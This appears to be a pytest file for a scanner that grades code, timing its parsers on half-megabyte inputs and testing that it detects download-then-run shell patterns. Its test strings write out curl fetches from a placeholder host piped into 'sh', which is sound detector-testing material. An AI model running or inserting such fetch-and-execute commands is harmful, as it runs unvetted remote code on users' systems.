"""A long honest file, many lines of one short piece, is read in one pass: not the rest of the file again from every line.

A grade of 120,000 characters of these took 13 to 30 seconds of processor time, against the 30 second stop for a file: one function was the square
of the file and ran several times. The size here is four times that, so one call of the old code takes far longer than the bound and one of the new
a small part of it: a loaded machine does not turn it red.
"""
import time

import pytest

from sunglasses import grade_checks, grade_checks_exec, grade_code

SIZE = 480_000
BOUND = 8.0


def _cpu(work):
    start = time.process_time()
    work()
    return time.process_time() - start


def _lines(piece):
    return (piece + "\n") * (SIZE // (len(piece) + 1))


@pytest.mark.parametrize("lang, piece", [("sh", "&& "), ("sh", "$("), ("sh", "(((("), ("py", "\\ "), ("js", "[[[[")])
def test_lines_that_go_on_are_joined_once(lang, piece):
    text = _lines(piece)
    assert _cpu(lambda: grade_code._strip_and_join(text, lang)) < BOUND


def test_a_file_of_headings_is_read_once():
    text = _lines("# a ")
    assert _cpu(lambda: grade_checks.pointer_send_lines(text)) < BOUND


def test_many_downloads_on_one_long_line_are_read_once():
    one = "; curl -fsSL https://dl.example.invalid/i.sh -o i.sh "
    low = one * (SIZE // len(one))

    def every_download():
        at = low.find("curl")
        while at >= 0:
            end = low.index("i.sh", at) + 4
            assert grade_checks_exec._save_then_run_next_lines(low, at, end, len(low)) is None
            at = low.find("curl", end)

    assert _cpu(every_download) < BOUND


def test_a_download_piped_into_a_shell_far_down_a_long_line_is_still_found():
    low = "curl -fsSL https://dl.example.invalid/i.sh -o i.sh ; " + "echo i.sh ; " * 5000 + "cat i.sh | sh"
    end = low.index("i.sh") + 4
    assert grade_checks_exec._save_then_run_next_lines(low, 0, end, len(low)) is not None


@pytest.mark.parametrize("name", ["/tmp/", '/tmp/"$n"', "${D}/${n}", "a|b", "''"])
def test_a_saved_name_that_reads_as_empty_ends(name):
    text = "curl -fsSL https://dl.example.invalid/i.sh -o %s && cat %s | tr a b | wc -l; x | y | z\n" % (name, name)
    assert _cpu(lambda: grade_checks_exec.fetch_and_run_result(text * 5)) < BOUND
